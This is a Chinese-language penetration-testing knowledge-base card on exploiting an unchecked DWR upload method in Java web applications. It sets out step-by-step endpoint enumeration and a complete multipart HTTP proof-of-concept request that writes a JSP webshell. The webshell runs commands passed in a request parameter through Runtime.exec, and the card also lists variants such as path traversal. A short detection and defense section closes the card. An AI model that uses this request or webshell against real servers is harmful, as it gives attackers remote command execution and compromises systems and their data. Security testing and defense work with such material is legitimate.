---
id: web-java-framework-dwr-plaincall-upload-inputstream-webshell
title: DWR 暴露上传方法（InputStream+fileName）未校验后缀：plaincall multipart 调用把 fileName 改成 .jsp 直写 WebShell
type: scenario
domain: web
path: web/java/framework
technique: dwr-plaincall-inputstream-upload-webshell
tags:
- java
- dwr
- file-upload
- webshell
- unauth
- multipart
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-20'
updated: '2026-11-20'
verification:
  verified_by: verifier-V975
  verified_at: '2026-11-20T21:09:17+08:00'
  notes: 已对照原文及18张图核对：源码 upload(InputStream,String) 拼接 uploadPath/随机串/fileName 且仅取扩展名不校验、dwr.xml ExtAjax 映射、本地 plaincall multipart 请求结构（c0-param0 文件部件 + c0-param1=string:1.jsp）与响应 url=.../017072/1.jsp、extName=jsp 均与图一致；将“无需登录”改为条件表述（目标实际上传画面来自本地测试环境，未证明目标端点鉴权状态）；未实机复现。DWR SQLi 草稿已在 ingest/rejected 且与现有 verified 卡重复
url: /docs/web/java/framework/web-java-framework-dwr-plaincall-upload-inputstream-webshell/
draft: false
kb_aliases:
- DWR 文件上传
- dwr.xml upload 方法
- c0-param0 InputStream
- DWR multipart/form-data
- 站群系统 DWR Getshell
- DWR interface js 枚举上传方法
---

## 一句话结论

DWR 暴露的业务方法 `upload(InputStream is, String fileName)` 把输入流原样写到 `上传根目录/随机串/fileName`，虽然取了扩展名却从不校验；DWR 会把 `InputStream` 参数映射为 `multipart/form-data` 的文件部件、把 `String fileName` 映射为普通字段，攻击者构造 plaincall 调用时把 `c0-param1` 写成 `1.jsp`、在 `c0-param0` 文件部件里放 JSP 内容，即可在 Web 目录落地 WebShell（DWR 未接入登录鉴权时无需登录）。

## 原理

- **暴露方式**：`dwr.xml` 中 `<create creator="new" javascript="ExtAjax"><param name="class" value="...ExtAjax"/></create>` 把类暴露为 JS 名 `ExtAjax`；DWR 会自动生成 `/dwr/interface/ExtAjax.js`，并把允许的方法（含参数类型）暴露出来。有源码时直接看 `dwr.xml` 的映射；无源码时访问 `/dwr/index.html`、`/dwr/test/<类名>` 或从页面里找 `/dwr/interface/*.js`。
- **DWR 如何绑定 InputStream**：普通参数是 `c0-param0=string:值`；当方法第一个参数是 `InputStream` 时，请求要改为 `multipart/form-data`，`c0-param0` 变成一个带 `filename` 与 `Content-Type` 的文件部件，其字节流就是 `InputStream` 的内容；后续的 `String fileName` 仍是普通字段 `c0-param1=string:<值>`。
- **漏洞根因**：服务端逻辑为 `file = uploadPath + "/" + 随机串 + "/" + fileName`，再用 `FileUtils.copyInputStreamToFile(is, f)` 写入；`FilenameUtils.getExtension(fileName)` 只被放进返回的 JSON（extName），没有做白名单、内容校验或重命名。于是文件名完全可控，`fileName=1.jsp` 就让最终路径以 `.jsp` 结尾。
- **为什么能直接执行**：上传目录位于 Web 根内，JSP 容器按后缀解析；DWR 的响应 JSON 会回显 `url`/`originName` 等字段，攻击者不用猜随机目录即可访问落地文件。
- **与调用普通方法的区别**：普通方法只需 `application/x-www-form-urlencoded` 的 `c0-param0=string:...`；上传方法的报文必须是 multipart，且要保留 DWR 自带的 `nextReverseAjaxIndex`、`c0-scriptName`、`c0-methodName`、`c0-id`、`batchId`、`instanceId`、`page`、`scriptSessionId` 等字段，否则 DWR 引擎不解析。

## 触发条件

- 目标使用 DWR 且存在被暴露的、参数包含 `InputStream`（或 MultipartFile）与文件名的上传方法。
- 方法内部未校验扩展名/内容类型，上传目录在 Web 根内且可执行 JSP。
- DWR servlet 未接入登录鉴权，`/dwr/*` 可从外网访问；`debug=true` 或 `interface/*.js` 可读时更易枚举。
- 随机目录可被创建或已存在（不同实现可能 `mkdirs`，也可能要求目录已存在；失败时根据响应调整）。

## 利用步骤

1. 找接口：有源码看 `dwr.xml` 的 `<create>` 与类方法；无源码访问 `/dwr/index.html`、`/dwr/test/<类名>`，或在 HTML/JSP 中找 `/dwr/interface/*.js`，从中提取 scriptName、methodName 与参数个数（`upload(` 有两个参数）。
2. 判断参数语义：若方法签名是 `upload(InputStream is, String fileName)`，第一个参数走文件部件，第二个参数传目标文件名；若只有一个 InputStream 参数，则文件名通常取自部件自身的 `filename`，同样可改。
3. 构造 multipart 请求到 `POST /dwr/call/plaincall/<任意串>.dwr`，把 `c0-param0` 作为文件部件（`filename=test.png`、`Content-Type: image/png`，内容为 JSP 代码），`c0-param1=string:1.jsp`。
4. 发送后在响应中查找 `url`、`originName`、`extName` 等 JSON 字段，得到落地路径（如 `/上传目录/随机串/1.jsp`）。
5. 访问该路径验证 WebShell；若返回源码而非执行，说明目录不解析 JSP，换可解析后缀（jspx、jspf 视容器配置）或结合解析漏洞。
6. 清理上传文件并记录请求/响应作为证据。

## PoC

```http
POST /dwr/call/plaincall/dwrtest.upload.dwr HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary7j0MGFj9M9Cr151J

------WebKitFormBoundary7j0MGFj9M9Cr151J
Content-Disposition: form-data; name="nextReverseAjaxIndex"

0
------WebKitFormBoundary7j0MGFj9M9Cr151J
Content-Disposition: form-data; name="c0-scriptName"

ExtAjax
------WebKitFormBoundary7j0MGFj9M9Cr151J
Content-Disposition: form-data; name="c0-methodName"

upload
------WebKitFormBoundary7j0MGFj9M9Cr151J
Content-Disposition: form-data; name="c0-id"

0
------WebKitFormBoundary7j0MGFj9M9Cr151J
Content-Disposition: form-data; name="c0-param0"; filename="test.png"
Content-Type: image/png

<% if("023".equals(request.getParameter("pwd"))){ java.io.InputStream in = Runtime.getRuntime().exec(request.getParameter("cmd")).getInputStream(); } %>
------WebKitFormBoundary7j0MGFj9M9Cr151J
Content-Disposition: form-data; name="c0-param1"

string:1.jsp
------WebKitFormBoundary7j0MGFj9M9Cr151J
Content-Disposition: form-data; name="batchId"

1
------WebKitFormBoundary7j0MGFj9M9Cr151J
Content-Disposition: form-data; name="instanceId"

0
------WebKitFormBoundary7j0MGFj9M9Cr151J
Content-Disposition: form-data; name="page"

/任意页面.jsp
------WebKitFormBoundary7j0MGFj9M9Cr151J
Content-Disposition: form-data; name="scriptSessionId"

<DWRSESSIONID 或接口 js 中的值>
------WebKitFormBoundary7j0MGFj9M9Cr151J--
```

响应中关注：

```json
{"url":"/upload/017072/1.jsp","originName":"1.jsp","extName":"jsp","size":123}
```

## 变体与关联

- **文件名路径穿越**：`fileName` 未做 `FilenameUtils.getName` 时可用 `../` 写到其它目录；本方法先取了扩展名但未清洗文件名，视实现可尝试目录穿越。
- **仅有一个 InputStream 参数**：文件名取自 multipart 部件的 `filename`，把部件 filename 改为 `1.jsp` 即可。
- **DWR 调用基础设施**：debug 页/exec 端点与 plaincall/interface js 的通用发现方法见 [[web-java-framework-dwr-debug-index-exec-unauth-method-invoke]]、[[web-java-framework-dwr-plaincall-interface-js-unauth-config-leak]]。
- **上传限制**：若服务端只允许图片内容，可做图片马配合文件包含/解析；若扩展名白名单严格，转看文件上传层的绕过手法。
- **边界**：DWR servlet 有统一鉴权、上传方法未暴露、文件名被服务端强制重命名且目录不解析脚本时，本链不成立。

## 检测与防御

- **不暴露上传方法**：DWR 的 `<create>` 只允许必要类与方法（`<include method>`），上传类不通过 DWR 暴露；`debug` 关闭，`interface/*.js` 不应匿名可读（但仍不能替代鉴权）。
- **服务端校验**：扩展名白名单、内容/魔术字节校验、服务端随机重命名；上传目录移出 Web 根或禁止脚本执行。
- **鉴权**：DWR servlet 接入登录/权限过滤器，敏感方法做二次授权。
- **检测**：`/dwr/call/plaincall/*` 出现 multipart 且 `c0-param1` 为脚本后缀；上传目录新增 jsp/jspx 文件；DWR 接口被匿名高频调用。
